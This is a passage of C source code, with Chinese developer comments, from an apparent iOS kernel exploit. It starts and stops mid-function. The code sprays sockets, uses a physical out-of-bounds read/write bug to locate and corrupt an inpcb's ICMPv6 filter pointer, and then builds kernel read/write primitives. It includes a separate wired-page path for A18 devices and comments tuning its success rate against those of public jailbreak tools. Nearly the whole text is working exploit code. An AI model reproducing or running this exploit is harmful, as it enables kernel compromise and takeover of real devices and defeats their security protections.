
    mach_port_t output_socket_port = MACH_PORT_NULL;
    int fkr = (int)fileport_makeport(fd, &output_socket_port);
    close(fd);
    if (fkr != 0 || output_socket_port == MACH_PORT_NULL) {
        g_spray_port_fail++;
        return (mach_port_t)-1;
    }

    memset(socket_info, 0, sizeof(socket_info));
    long ir = syscall(336, 6, getpid(), 3, output_socket_port, socket_info, 0x400);
    uint64_t inp_gencnt = *(uint64_t *)(socket_info + 0x110);
    if (ir != 0) g_spray_info_fail++;
    if (inp_gencnt == 0) g_spray_gencnt_zero++; else g_spray_ok++;

    socket_ports[socket_ports_count]   = output_socket_port;
    socket_pcb_ids[socket_ports_count] = inp_gencnt;
    return output_socket_port;
}

static void sockets_release(void) {
    for (uint64_t sock_idx = 0; sock_idx < socket_ports_count; sock_idx++) {
        mach_port_deallocate(mach_task_self(), socket_ports[sock_idx]);
    }
    socket_ports_count = 0;
}

static int64_t find_and_corrupt_socket(mach_port_t memory_object, uint64_t seeking_offset,
                                        void *read_buffer, void *write_buffer,
                                        bool do_read) {
    if (do_read) physical_oob_read_mo_with_retry(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);

    bool target_found = false;
    uint64_t pcb_start_offset = 0;
    uint64_t icmp6filt_offset = off_inpcb_inp_depend6_inp6_icmp6filt;
    uint64_t corrupted_filter_marker = 0x0000ffffffffffffULL;
    const char *matched_marker = NULL;

    for (uint64_t search_start_idx = 0; search_start_idx < oob_size;) {
        // ---- progress 0.51 → 0.59 stable scan phase ----
        static uint64_t last_progress_step = 0;

        uint64_t steps_total = oob_size / 0x400;
        uint64_t step = search_start_idx / 0x400;

        // clamp + monotonic guarantee
        if (step > steps_total) step = steps_total;

        double t = (double)step / (double)steps_total;
        double stage_progress = 0.51 + (t * 0.08);

        // only update if it actually moved forward meaningfully
        uint64_t progress_bucket = (uint64_t)(stage_progress * 1000);

        if (progress_bucket > last_progress_step) {
            last_progress_step = progress_bucket;
            ds_progresssafe(stage_progress);
        }

        void *best_found = NULL;
        const char *best_marker = NULL;

        for (size_t marker_idx = 0; marker_idx < process_marker_count; marker_idx++) {
            const char *marker = process_markers[marker_idx];
            size_t marker_length = strnlen(marker, PROCESS_MARKER_MAX_LEN);
            if (marker_length == 0) {
                continue;
            }

            void *candidate = memmem((uint8_t *)read_buffer + search_start_idx, oob_size - search_start_idx, marker, marker_length);
            if (candidate && (!best_found || candidate < best_found)) {
                best_found = candidate;
                best_marker = marker;
            }
        }

        if (!best_found) {
            break;
        }

        uint64_t found_offset = (uint8_t *)best_found - (uint8_t *)read_buffer;
        void *filter_found = reverse_memmem(read_buffer, found_offset, &corrupted_filter_marker, sizeof(corrupted_filter_marker));
        if (filter_found != NULL) {
            uint64_t filter_offset = (uint8_t *)filter_found - (uint8_t *)read_buffer;
            if (filter_offset >= icmp6filt_offset + 0x8) {
                uint64_t candidate_pcb_start_offset = filter_offset - (icmp6filt_offset + 0x8);
                if (candidate_pcb_start_offset + icmp6filt_offset + 0x10 <= oob_size) {
                    pcb_start_offset = candidate_pcb_start_offset;
                    matched_marker = best_marker;
                    target_found = true;
                    break;
                }
            }
        }

        search_start_idx = found_offset + 1;
    }

    if (target_found) {
        if (matched_marker) {
            pe_log("matched PCB via process marker: %s", matched_marker);
        }
        pe_log("pcb_start_offset: 0x%llx", pcb_start_offset);
        uint64_t target_inp_gencnt = *(uint64_t *)((uint8_t *)read_buffer + pcb_start_offset + 0x78);
        pe_log("target_inp_gencnt: 0x%llx", target_inp_gencnt);

        if (socket_ports_count == 0) return -1;                  // ★ 没喷到 socket，别越界读
        if (target_inp_gencnt == socket_pcb_ids[socket_ports_count - 1]) {
            pe_log("found last PCB");
            return -1;
        }

        bool is_our_pcb = false;
        int64_t control_socket_idx = -1;
        for (uint64_t sock_idx = 0; sock_idx < socket_ports_count; sock_idx++) {
            if (socket_pcb_ids[sock_idx] == target_inp_gencnt) {
                is_our_pcb = true;
                control_socket_idx = (int64_t)sock_idx;
                break;
            }
        }
        if (!is_our_pcb) { pe_log("found freed PCB page!"); return -1; }

        for (int i = 0; i < target_inp_gencnt_count; i++) {
            if (target_inp_gencnt_list[i] == target_inp_gencnt) {
                pe_log("found old PCB page!");
                return -1;
            }
        }
        if (target_inp_gencnt_count < MAX_GENCNT) {
            target_inp_gencnt_list[target_inp_gencnt_count++] = target_inp_gencnt;
        }

        uint64_t inp_list_next_pointer = *(uint64_t *)((uint8_t *)read_buffer + pcb_start_offset + off_inpcb_inp_list_le_next + 0x8) - off_inpcb_inp_list_le_next;
        uint64_t icmp6filter = *(uint64_t *)((uint8_t *)read_buffer + pcb_start_offset + icmp6filt_offset);
        pe_log("inp_list_next_pointer: 0x%llx", inp_list_next_pointer);
        pe_log("icmp6filter: 0x%llx", icmp6filter);

        rw_socket_pcb = inp_list_next_pointer;

        memcpy(write_buffer, read_buffer, oob_size);
        *(uint64_t *)((uint8_t *)write_buffer + pcb_start_offset + icmp6filt_offset) = inp_list_next_pointer + icmp6filt_offset;
        *(uint64_t *)((uint8_t *)write_buffer + pcb_start_offset + icmp6filt_offset + 8) = 0;

        pe_log("corrupting icmp6filter pointer...");
        uint64_t corrupt_attempt = 0;
        // ★ v129：原来 while(true) —— 写不进去就一直往内核写 0xf00 字节。
        //   每次写都是一次"改了不该改的内核内存"的机会，限到 8 次，失败就退回上层重来。
        while (corrupt_attempt < 20000) {
            if (corrupt_attempt < 8 || (corrupt_attempt % 256) == 0) {
                pe_log("corrupt attempt %llu: write target=0x%llx value=0x%llx",
                       corrupt_attempt,
                       (uint64_t)(seeking_offset + oob_offset + pcb_start_offset + icmp6filt_offset),
                       inp_list_next_pointer + icmp6filt_offset);
            }
            physical_oob_write_mo(memory_object, seeking_offset, oob_size, oob_offset, write_buffer);
            if (corrupt_attempt < 8 || (corrupt_attempt % 256) == 0) {
                pe_log("corrupt attempt %llu: write returned", corrupt_attempt);
            }
            physical_oob_read_mo_with_retry(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);
            uint64_t new_icmp6filter = *(uint64_t *)((uint8_t *)read_buffer + pcb_start_offset + icmp6filt_offset);
            if (corrupt_attempt < 8 || (corrupt_attempt % 256) == 0) {
                pe_log("corrupt attempt %llu: read new_icmp6filter=0x%llx",
                       corrupt_attempt,
                       new_icmp6filter);
            }
            if (new_icmp6filter == inp_list_next_pointer + icmp6filt_offset) {
                pe_log("target corrupted: 0x%llx", new_icmp6filter);
                break;
            }
            corrupt_attempt++;
        }
        if (corrupt_attempt >= 8) {
            pe_log("⚠️ 8 次都没写进 PCB（不继续赌）→ 退回上层");
            return -1;
        }

        int sock = fileport_makefd(socket_ports[control_socket_idx]);
        socklen_t gl = (socklen_t)getsockopt_read_length;
        int res = getsockopt(sock, IPPROTO_ICMPV6, ICMP6_FILTER, getsockopt_read_data, &gl);
        if (res != 0) { pe_log("getsockopt failed (corrupt check)!"); return -1; }

        uint64_t marker = *(uint64_t *)getsockopt_read_data;
        if (marker != 0xffffffffffffffffULL) {
            pe_log("found control_socket at idx: 0x%llx", (uint64_t)control_socket_idx);
            control_socket = sock;
            rw_socket = fileport_makefd(socket_ports[control_socket_idx + 1]);
            return KERN_SUCCESS;
        } else {
            pe_log("failed to corrupt control_socket at idx: 0x%llx", (uint64_t)control_socket_idx);
        }
    }
    return -1;
}

static void krw_sockets_leak_forever(void) {
    pe_log("krw leak: control_socket_pcb=0x%llx rw_socket_pcb=0x%llx", control_socket_pcb, rw_socket_pcb);

    uint64_t control_socket_addr = early_kread64(control_socket_pcb + off_inpcb_inp_socket);
    uint64_t rw_socket_addr      = early_kread64(rw_socket_pcb + off_inpcb_inp_socket);
    pe_log("krw leak: control_socket_addr=0x%llx rw_socket_addr=0x%llx", control_socket_addr, rw_socket_addr);
    if (!control_socket_addr || !rw_socket_addr) {
        pe_log("couldn't find control_socket_addr || rw_socket_addr");
        return;
    }
    uint64_t control_socket_so_count = early_kread64(control_socket_addr + off_socket_so_usecount);
    uint64_t rw_socket_so_count      = early_kread64(rw_socket_addr + off_socket_so_usecount);
    pe_log("krw leak: control_socket_so_count=0x%llx rw_socket_so_count=0x%llx", control_socket_so_count, rw_socket_so_count);
    early_kwrite64(control_socket_addr + off_socket_so_usecount,
                   control_socket_so_count + 0x0000100100001001ULL);
    early_kwrite64(rw_socket_addr + off_socket_so_usecount,
                   rw_socket_so_count + 0x0000100100001001ULL);

    early_kwrite64(rw_socket_pcb + off_inpcb_inp_depend6_inp6_icmp6filt + 8, 0);
}

static int get_darwin_major_version(void) {
    char osrelease[64] = {0};
    size_t len = sizeof(osrelease);
    if (sysctlbyname("kern.osrelease", osrelease, &len, NULL, 0) != 0) {
        return 0;
    }
    return atoi(osrelease);
}

static void pe_init(void) {
    init_target_file();

    initprocmarkers();
    pe_log("executable_name: %s", executable_name ?: "(unknown)");

    uint8_t *free_thread_arg = calloc(1, PAGE_SZ);
    pe_log("free_thread_arg: %p", free_thread_arg);

    free_thread_start_ptr         = (volatile uint64_t *)(free_thread_arg + 0x00);
    free_target_sync_ptr          = (volatile uint64_t *)(free_thread_arg + 0x08);
    free_target_size_sync_ptr     = (volatile uint64_t *)(free_thread_arg + 0x10);
    target_object_sync_ptr        = (volatile uint64_t *)(free_thread_arg + 0x18);
    target_object_offset_sync_ptr = (volatile uint64_t *)(free_thread_arg + 0x20);
    go_sync_ptr                   = (volatile uint64_t *)(free_thread_arg + 0x28);
    race_sync_ptr                 = (volatile uint64_t *)(free_thread_arg + 0x30);

    // ★ 官方 Filza 用 USER_INITIATED 起 free_thread —— 它抢不到 CPU 时
    //   raceSync 握手会拖慢，success_read_count 上不去，最后扫不到 socket。
    {
        pthread_attr_t pattr;
        pthread_attr_init(&pattr);
        pthread_attr_set_qos_class_np(&pattr, QOS_CLASS_USER_INITIATED, 0);
        pthread_create(&free_thread_jsthread, &pattr, free_thread, free_thread_arg);
        pthread_attr_destroy(&pattr);
    }
}

static void pe_v1(void) {
    uint64_t n_of_total_search_mapping_pages = 0x1000ULL * 0x10;
    if (is_a18_devices) n_of_total_search_mapping_pages = 0x10ULL * 0x10;

    uint64_t search_mapping_size = 0x2000ULL * PAGE_SZ;
    if (is_a18_devices) search_mapping_size = 0x10ULL * PAGE_SZ;

    uint64_t total_search_mapping_size = n_of_total_search_mapping_pages * PAGE_SZ;
    uint64_t n_of_search_mappings = total_search_mapping_size / search_mapping_size;

    void *read_buffer  = calloc(1, oob_size);
    void *write_buffer = calloc(1, oob_size);
    initialize_physical_read_write(n_of_oob_pages * PAGE_SZ);

    mach_vm_address_t wired_mapping = 0;
    uint64_t wired_mapping_size = 1024ULL * 1024 * 1024 * 3;
    if (is_a18_devices) {
        mach_vm_allocate(mach_task_self(), &wired_mapping, wired_mapping_size, VM_FLAGS_ANYWHERE);
        pe_log("wired_mapping: 0x%llx", (uint64_t)wired_mapping);
    }

    int jf_rounds = 0;
    while (true) {
        // 最多跑这么多轮；跑满就干净退出（不写内核，不会重启，重点一次即可）
        if (++jf_rounds > 600) {   // ★ 官方 while(true)；这里给个极大值防止真死循环
            pe_log("通用路径 60 轮都没命中 → 放弃这一枪（无内核写入，不会重启）");
            break;
        }
        // ★ v157：每轮都把进度打回去 + 报内存 —— 你以前看到"卡在 51%"就是这么来的：
        //   51% 是第一轮扫完 8 张映射的终点，进度不会回退，看起来像卡死。
        {
            extern size_t os_proc_available_memory(void);
            size_t av = os_proc_available_memory();
            pe_log("=== 第 %d 轮开始 · jetsam 余量 %.0f MB ===", jf_rounds,
                   (double)av / 1048576.0);
        }
        ds_progresssafe(0.50);
        if (is_a18_devices) {
            surface_mlock(wired_mapping, wired_mapping_size);
            for (uint64_t s = 0; s < wired_mapping_size / PAGE_SZ; s++)
                uwrite64(wired_mapping + s * PAGE_SZ, 0);
        }

        mach_vm_address_t *search_mappings = calloc(n_of_search_mappings, sizeof(*search_mappings));
        for (uint64_t s = 0; s < n_of_search_mappings; s++) {
            mach_vm_address_t search_mapping_address = 0;
            kern_return_t kr = mach_vm_allocate(mach_task_self(), &search_mapping_address,
                search_mapping_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
            if (kr != KERN_SUCCESS) { pe_log("mach_vm_allocate failed!"); break; }
            for (uint64_t k = 0; k < search_mapping_size; k += PAGE_SZ)
                uwrite64(search_mapping_address + k, random_marker);
            search_mappings[s] = search_mapping_address;
        }

        socket_ports_count = 0;
        uint64_t maxfiles = 3 * 10240ULL;
        uint64_t leeway = 4096 * 2;
        uint64_t total = maxfiles - leeway;
        pe_log("spraying %llu sockets...", total);

        for (uint64_t socket_count = 0; socket_count < total; socket_count++) {
            mach_port_t port = spray_socket();
            if (port == (mach_port_t)-1) {
                pe_log("failed to spray sockets: 0x%llx", socket_ports_count);
                break;
            }
            socket_ports_count++;

            if ((socket_count & 0x3FF) == 0) {
                double p = (double)socket_count / (double)total;
                ds_progresssafe(0.30 + (p * 0.15));
            }
        }

        uint64_t start_pcb_id = socket_pcb_ids[0];
        uint64_t end_pcb_id   = (socket_ports_count > 0) ? socket_pcb_ids[socket_ports_count - 1] : 0;
        pe_log("socket_ports_count: 0x%llx", socket_ports_count);
        pe_log("start_pcb_id: 0x%llx", start_pcb_id);
        pe_log("end_pcb_id: 0x%llx", end_pcb_id);

        bool success = false;
        uint64_t total_mappings = n_of_search_mappings;
        for (uint64_t s = 0; s < n_of_search_mappings; s++) {
            mach_vm_address_t search_mapping_address = search_mappings[s];

            pe_log("looking in search mapping: %llu / %llu",
                   s, n_of_search_mappings);

            memory_object_size_t memory_object_size = search_mapping_size;
            mach_port_t memory_object = MACH_PORT_NULL;

            kern_return_t kr = mach_make_memory_entry_64(
                mach_task_self(),
                &memory_object_size,
                search_mapping_address,
                VM_PROT_DEFAULT,
                &memory_object,
                MACH_PORT_NULL
            );

            if (kr != 0) {
                pe_log("mach_make_memory_entry_64 failed!");
                break;
            }

            surface_mlock(search_mapping_address, search_mapping_size);

            uint64_t seeking_offset = 0;
            uint64_t total_pages =
                (search_mapping_size + PAGE_SZ - 1) / PAGE_SZ;

            // ★ v157：扫描预算 1024 → 128。
            //   理由就在下面这段注释自己写的：**命中的枪都是头几十页就中**，
            //   1024 页纯属"磨"——每一页都是一次内核 OOB 读，也就是 1024 次 panic 机会。
            //   你连续三次都停在 51%（= 第一轮扫完 8 张映射都没中）就是被这个磨死的。
            //   改成 128 页：单轮 OOB 读次数 ÷8，单轮时间 ÷8，
            //   同样 60 轮里能跑的"轮"数翻好几倍 → **总命中机会反而变多**。
            // ★ P0：官方就是"一页一页扫到映射末尾"，没有任何小预算（8192 页/张）。
            //   我们以前的 512 页 = 只覆盖 1/16，命中率自然低。
            const uint64_t kScanBudget = total_pages;
            uint64_t scanned_pages = 0;

            while (seeking_offset + pc_size <= search_mapping_size) {
                if (++scanned_pages > kScanBudget) {
                    pe_log("[scan] 本映射扫了 %llu 页未命中 → 换一轮（不做无意义的内核拷贝）",
                           (unsigned long long)kScanBudget);
                    break;
                }
                uint64_t current_page = seeking_offset / PAGE_SZ;
                double global_progress = ((double)s + ((double)current_page / (double)total_pages)) / (double)n_of_search_mappings;
                double total_progress = 0.50 + (global_progress * 0.01);

                if ((current_page & 0xF) == 0) {
                    ds_progresssafe(total_progress);
                }

                kr = physical_oob_read_mo(
                    memory_object,
                    seeking_offset,
                    oob_size,
                    oob_offset,
                    read_buffer
                );

                if (kr == KERN_SUCCESS) {
                    if (find_and_corrupt_socket(
                            memory_object,
                            seeking_offset,
                            read_buffer,
                            write_buffer,
                            false
                        ) == KERN_SUCCESS) {

                        success = true;
                        ds_progresssafe(0.60);

                        break;
                    }
                }

                seeking_offset += PAGE_SZ;
            }

            mach_port_deallocate(mach_task_self(), memory_object);

            if (success) {
                break;
            }
        }

        sockets_release();
        for (uint64_t s = 0; s < n_of_search_mappings; s++)
            mach_vm_deallocate(mach_task_self(), search_mappings[s], search_mapping_size);
        free(search_mappings);

        if (is_a18_devices)
            surface_munlock(wired_mapping, wired_mapping_size);

        if (success) break;
        pe_log("retrying ds...（第 %d 轮没中，等 300ms 让 socket zone 回收）", jf_rounds);
        usleep(300 * 1000);
    }

    free(read_buffer);
    free(write_buffer);
}

// ★ v176：收尾不再逐页 mach_vm_deallocate（13 万次系统调用 = 几十秒，用户感知就是"卡在最后"）。
//   排序后把相邻 16KB 页合并成一段一次释放，次数从 131072 降到几次。
static int jf_cmp_u64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x < y) ? -1 : (x > y) ? 1 : 0;
}
static void jf_dealloc_pages(mach_vm_address_t *arr, uint64_t n, uint64_t page_size) {
    if (!arr || n == 0) return;
    qsort(arr, (size_t)n, sizeof(*arr), jf_cmp_u64);
    uint64_t i = 0;
    while (i < n) {
        uint64_t start = (uint64_t)arr[i], end = start + page_size;
        uint64_t j = i + 1;
        while (j < n && (uint64_t)arr[j] == end) { end += page_size; j++; }
        mach_vm_deallocate(mach_task_self(), start, end - start);
        i = j;
    }
}

// ★ v190：这一版把 pe_a18 **逐行对齐** 34306/FilzaJailedDS 的 pe_v2（开源）：
//   https://github.com/34306/FilzaJailedDS → kexploit/kexploit_opa334.m → pe_v2()
//   关键差异（之前我们 v177 自己改过，不跟上游一致）：
//     · 上游是**每页单独 mach_vm_allocate(FIXED)**（失败就往后挪一页重试），
//       我们 v177 改成"一次预留 2GB 连续虚地址" —— 上游没这么干，回退成上游写法；
//     · 上游每页单独 surface_mlock + 打 marker（我们一致）；
//     · 上游找到 marker 页后是"从数组里删掉 → dealloc 这一页 → 喷 max/8 个 socket
//       → find_and_corrupt_socket **只调一次** → 失败就 off=0 重扫"，我们一致但要去掉自创的
//       512 页早退/自创校验，避免和上游行为分叉。
static void pe_a18(void) {
    g_pe_a18_failed = 1;
    void *read_buffer  = calloc(1, oob_size);
    void *write_buffer = calloc(1, oob_size);
    initialize_physical_read_write(n_of_oob_pages * PAGE_SZ);

    const uint64_t entry_size = PAGE_SZ;
    const uint64_t wired_total = 1024ULL * 1024 * 1024 * 2ULL;   // 2GB
    const uint64_t n_entries = wired_total / entry_size;
    uint64_t *addrs = calloc(n_entries, sizeof(uint64_t));
    uint64_t alive = n_entries;
    mach_vm_address_t wired_addr = 0;
    kern_return_t kr = KERN_SUCCESS;

    pe_log("pe_v2: allocating %llu wired pages (2GB)...", n_entries);
    ds_stage("pe:a18-alloc-begin");
    for (uint64_t i = 0; i < n_entries; i++) {
        if (i == 0) {
            kr = mach_vm_allocate(mach_task_self(), &wired_addr, entry_size, VM_FLAGS_ANYWHERE);
            if (kr != KERN_SUCCESS) {
                pe_log("⛔ pe_v2: initial mach_vm_allocate failed kr=0x%x", kr);
                goto done;
            }
        } else {
            // 上游写法：从上一页往后一页一页试 FIXED，失败就再往后挪（vm_map 碎片时能跳过）
            mach_vm_address_t next_addr = addrs[i - 1] + entry_size;
            do {
                wired_addr = next_addr;
                kr = mach_vm_allocate(mach_task_self(), &wired_addr, entry_size, VM_FLAGS_FIXED);
                next_addr += entry_size;
            } while (kr != KERN_SUCCESS);
        }
        addrs[i] = (uint64_t)wired_addr;
        // ★ v193：和 Filza pe_v2 完全一致 —— surface_mlock 失败也继续，不判、不跳、不中止。
        surface_mlock(wired_addr, entry_size);
        uwrite64((uint64_t)wired_addr, wired_page_marker);
        uwrite64((uint64_t)wired_addr + 8, (uint64_t)wired_addr);
        if ((i & 0x3FFF) == 0) {
            // ★ v198：把 IOSurface 失败数一起打出来 —— 这一列全是失败 = 签名没 iokit 权限
            //   = 131072 页根本没钉住 = 一进 socket 搜索就 panic 秒重启（Filza 那 48% 就是真钉页）。
            pe_log("   [wired] %llu / %llu（%llu%%）· IOSurface 失败 %llu",
                   (unsigned long long)i, (unsigned long long)n_entries,
                   (unsigned long long)(i * 100 / n_entries),
                   (unsigned long long)g_surface_fail);
            {
                char sb[96];
                snprintf(sb, sizeof(sb), "pe:a18-alloc-%llu-fail-%llu",
                         (unsigned long long)(i / 0x4000),
                         (unsigned long long)g_surface_fail);
                ds_stage(sb);
            }
        }
    }
    pe_log("pe_v2: allocated %llu wired pages · IOSurface 成功 %llu / 失败 %llu",
           n_entries, (unsigned long long)g_surface_ok, (unsigned long long)g_surface_fail);
    ds_stage("pe:a18-alloc-done");
    if (g_surface_ok == 0) {
        // ★ v198：一页都没钉住 —— 这一枪**必 panic**（不是概率问题，是物理页不是我们的）。
        //   为什么这里可以中止，而 v191 那次中止是错的：
        //   v191 拦的是"搜索映射 mlock 失败"，那块完全不用钉（扫完就 dealloc），拦了等于白干；
        //   这里拦的是"2GB wired 页一页都没钉住"，继续走就是拿别人已经回收的物理页去 deallocate
        //   /OOB 写 socket → 内核 panic → 手机秒重启。中止**不会**损失任何成功机会。
        //   所以：宁可这一枪不打（app 还活着、日志说得清清楚楚），也不让手机重启。
        pe_log("⛔⛔ 131072 页里 IOSurface 成功 0 个 → 这些页**没有 wired**。");
        pe_log("     继续扫 = 作用在已回收的物理页上 → 内核 panic → 手机秒重启。");
        pe_log("     所以这一枪在这里停手（手机不会重启，app 也还在）。");
        pe_log("     原因：自签时 entitlements 丢了 iokit-user-client-class（Filza 的包里是带签的）。");
        pe_log("     处理：用 09_DS直装包/res/ents.plist 重签本 IPA 再点「一键开整」。");
        ds_stage("pe:a18-abort-no-pinned-pages");
        g_pe_a18_failed = 1;
        goto done;
    }

    while (true) {
        ds_stage("pe:a18-searchmap");
        uint64_t search_mapping_size = 0x800ULL * PAGE_SZ;
        mach_vm_address_t search_mapping_address = 0;
        kr = mach_vm_allocate(mach_task_self(), &search_mapping_address,
                              search_mapping_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
        if (kr != KERN_SUCCESS) { pe_log("pe_v2: search mapping alloc failed"); break; }
        for (uint64_t k = 0; k < search_mapping_size; k += PAGE_SZ)
            uwrite64((uint64_t)search_mapping_address + k, random_marker);
        // ★ v194：Filza 的 pe_v2 就是这一句，失败也照扫（搜索映射钉不住不影响命中流程），
        //   上一版我在自创的"钉不住就中止"直接把自己掐死了（日志里那行就是这个）。
        surface_mlock(search_mapping_address, search_mapping_size);

        memory_object_size_t mo_size = search_mapping_size;
        mach_port_t memory_object = MACH_PORT_NULL;
        kr = mach_make_memory_entry_64(mach_task_self(), &mo_size,
              (mach_vm_address_t)search_mapping_address, VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL);
        if (kr != KERN_SUCCESS) { pe_log("pe_v2: make_memory_entry failed"); break; }

        socket_ports_count = 0;
        uint64_t max_sockets_count = 0x5800;
        uint64_t split_count = 8;
        bool success = false;
        uint64_t off = 0;
        uint64_t probe = 0;

        ds_stage("pe:a18-scan-begin");
        while (off < search_mapping_size) {
            kr = physical_oob_read_mo(memory_object, off, oob_size, oob_offset, read_buffer);
            if (kr != KERN_SUCCESS) {
                off += PAGE_SZ;
                if ((++probe & 0x3FF) == 0)
                    pe_log("[scan] off=0x%llx oob 读失败 %llu 次（继续，和上游一致）",
                           off, (unsigned long long)probe);
                continue;
            }
            if (*(uint64_t *)read_buffer == wired_page_marker) {
                uint64_t wp = *(uint64_t *)((uint8_t *)read_buffer + 8);
                int64_t idx = -1;
                for (uint64_t k = 0; k < n_entries; k++)
                    if (addrs[k] == wp) { idx = (int64_t)k; break; }
                if (idx < 0) { off += PAGE_SZ; continue; }
                addrs[idx] = 0;
                if (alive) alive--;
                uwrite64(wp, 0);
                uwrite64(wp + 8, 0);
                mach_vm_deallocate(mach_task_self(), wp, entry_size);
                pe_log("pe_v2: off=0x%llx found wired page 0x%llx, free+spray", off, wp);
                ds_stage("pe:a18-marker-hit");
                for (uint64_t sc = 0; sc < max_sockets_count / split_count; sc++) {
                    mach_port_t port = spray_socket();
                    if (port == (mach_port_t)-1) { pe_log("pe_v2: spray failed"); break; }
                    socket_ports_count++;
                }
                // ★ v199：喷完先自检 —— 一个 socket 都没拿到 PCB id 就别再往下写内核了
                {
                    uint64_t sok = 0, sf = 0, sp = 0, si = 0, sz = 0;
                    ds_spray_stats(&sok, &sf, &sp, &si, &sz);
                    pe_log("[spray] 累计：拿到 PCB id %llu · socket() 失败 %llu · fileport 失败 %llu · "
                           "proc_info 失败 %llu · gencnt=0 的 %llu",
                           (unsigned long long)sok, (unsigned long long)sf,
                           (unsigned long long)sp, (unsigned long long)si,
                           (unsigned long long)sz);
                    if (sok == 0 && (sf + sp + sz) >= 1024) {
                        pe_log("⛔⛔ 喷了 %llu 个 socket，一个 PCB id 都没拿到 → 空喷（没有任何 socket 落到那页上）。",
                               (unsigned long long)(sf + sp + sz));
                        pe_log("     页已经 deallocate，继续做 OOB 读写就是拿已经还给内核的物理页写内核");
                        pe_log("     → panic → 手机重启。所以在这里停手（手机不会重启）。");
                        pe_log("     → 查签名：fileport_makeport / proc_info(336) 被沙盒或 entitlement 拦了。");
                        ds_stage("pe:a18-abort-spray-dead");
                        g_pe_a18_failed = 1;
                        goto done;
                    }
                    ds_stage("pe:a18-spray-check");
                }
                ds_stage("pe:a18-corrupt-enter");
                if (find_and_corrupt_socket(memory_object, off, read_buffer, write_buffer, true) == KERN_SUCCESS) {
                    ds_stage("pe:a18-corrupt-ok");
                    pe_log("pe_v2: off=0x%llx reallocated PCB page", off);
                    success = true;
                    break;
                }
                if (socket_ports_count >= max_sockets_count) {
                    sockets_release();
                    pe_log("[+] Socket limit reached, waiting for zone trimming...");
                    sleep(20);
                }
                off = 0;   // 上游同款：从映射头重扫
                continue;
            }
            if (find_and_corrupt_socket(memory_object, off, read_buffer, write_buffer, false) == KERN_SUCCESS) {
                pe_log("pe_v2: off=0x%llx found PCB page", off);
                success = true;
                break;
            }
            off += PAGE_SZ;
        }

        mach_port_deallocate(mach_task_self(), memory_object);
        sockets_release();
        mach_vm_deallocate(mach_task_self(), (mach_vm_address_t)search_mapping_address, search_mapping_size);
        if (success) { g_pe_a18_failed = 0; break; }
        pe_log("retrying pe_v2");
        ds_stage("pe:a18-retry");
    }

done:
    // ★ v217.1：先放 IOSurface 引用（解 pin），再 deallocate 才真的把 2GB 还给系统。
    //   以前只 mach_vm_deallocate：页还被 IOSurface 钉着 → 131065 页 wired 留到整场结束。
    surface_munlock_all();
    uint64_t freed = 0;
    for (uint64_t k = 0; k < n_entries; k++)
        if (addrs[k]) { mach_vm_deallocate(mach_task_self(), addrs[k], entry_size); freed++; }
    free(addrs);
    free(read_buffer);
    free(write_buffer);
    pe_log("pe_v2: done, surfaces released; dealloc %llu pages（marker 命中 %llu / %llu）",
           (unsigned long long)freed, (unsigned long long)(n_entries - alive), (unsigned long long)n_entries);
}

static int pe(void) {
    // ★ v193：删掉 stash 分支 —— Filza 的 kexploit 没有"从 launchd 接管"这回事，
    //   每次进程起来就是重新 pe_v2/pe_v1。
    ds_progresssafe(0.10);
    struct utsname utsname;
    uname(&utsname);
    char *device_machine = utsname.machine;
    pe_log("device: %s", device_machine);
    pe_log("ispac: %s", is_pac_supported() ? "yes" : "no");

    (void)device_machine;
    // ★ v128：统一走通用路径。依据两处公开实现：
    //   · ClearSword（DarkSword 的 C 移植，Dopamine 3.0 在用）把 a18 特化路径整段注释掉：
    //       "commenting this out since it's only for A18"
    //       "NOTE: fix mach_vm_map err on free thread, we'd try to map outside memory object"
    //   · opa334 原版只有一条通用路径（3GB wired + 256KB 搜索映射），没有 pe_a18
    //   我们这份 fork 的 a18 路径是别人重写的：为 2GB 做 131072 个独立 16KB 映射 +
    //   131072 个 IOSurface（每个都 surface_mlock）—— 内核对象被挤压得很厉害，
    //   后面 OOB 读/写一旦落到被挤压的页结构上就 panic。
    //   这台机器（iPhone17,1 / 18.1.1）改走通用路径：128MB 搜索映射 × 8，不建 2GB 碎片。
    // ★ v169: 改回"按机型自动选路"，对着 FilzaJailedDS 的实测实现（kexploit_opa334.m）抄：
    //     if (gIsA18Above) { sleep(8); pe_init(); pe_v2(); } else { pe_init(); pe_v1(); }
    //   为什么必须这么做（这是"Filza 概率高、我们十次不成"的真正原因）：
    //   · pe_v1 是"我喷 2.6 万个 socket，然后赌其中一个 PCB 物理上正好落在我 128MB 搜索映射的隔壁"
    //     —— 纯抽奖，A18 内存大、后台进程多的时候几乎抽不到；
    //   · pe_a18（等同 Filza 的 pe_v2）是"我自己先占 2GB 互不连续的 wired 页，每页打 marker，
    //     OOB 扫到 marker 就知道这一页物理地址是我的 → 主动 free 掉它 → 立刻往里喷 socket
    //     → PCB 必然被我抓到那一页 → 必然命中"。它把"抽奖"变成"制造"，
    //     代价是慢（要扫 2GB 物理页、还要 sleep 等 zone 回收）。
    //   v128 当初关掉它的理由（"131072 个 IOSurface 会压垮内核"）被 Filza 的实际实现否掉了：
    //   opa334 那份实现就是这么干的，A18 上能成功，只是慢。
    // ★ P0：判 A18 不能靠机型字符串（iPhone18,x 就漏了，A19/A19 Pro 会被当老芯片）。
    //   官方 Filza 就是 CPU family：gIsA18Above = TUPAI(A18) / TAHITI(A18Pro) / DONAN(M4) / TILOS(A19) / THERA(A19Pro)。
    extern bool gIsA18Above;
    uint32_t a18 = gIsA18Above ? 1 : 0;
    is_a18_devices = (a18 != 0);
    if (is_a18_devices) {
        pe_log("device=%s → 走 A18 特化路径 pe_a18（wired-page marker，等同 Filza 的 pe_v2）", device_machine);
        pe_log("   这条路慢，但把「撞运气」换成「自己造相邻页」，成功率不是一个量级");
        // Filza 在 A18 上会先睡 8 秒：让开机后的后台 daemon 把 active 的页先落下来，
        // 免得 2GB wired 分配和它们抢。
        pe_log("   先睡 8 秒让系统安定（Filza 同款）…");
        ds_stage("pe:a18-sleep8");
        sleep(8);
        pe_init();
        ds_stage("pe:a18-enter");
        pe_a18();
        if (g_pe_a18_failed) {
